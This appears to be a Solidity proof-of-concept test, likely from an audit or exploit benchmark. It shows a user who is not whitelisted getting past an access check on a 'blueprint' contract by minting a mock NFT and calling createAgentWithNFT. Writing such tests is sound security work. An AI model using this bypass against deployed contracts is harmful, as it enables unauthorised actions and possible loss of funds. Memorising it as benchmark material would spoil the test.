// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xCAFE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("attackerProject");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "base64Proposal",
            address(0),
            "https://example.com",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created"
        );
    }
}
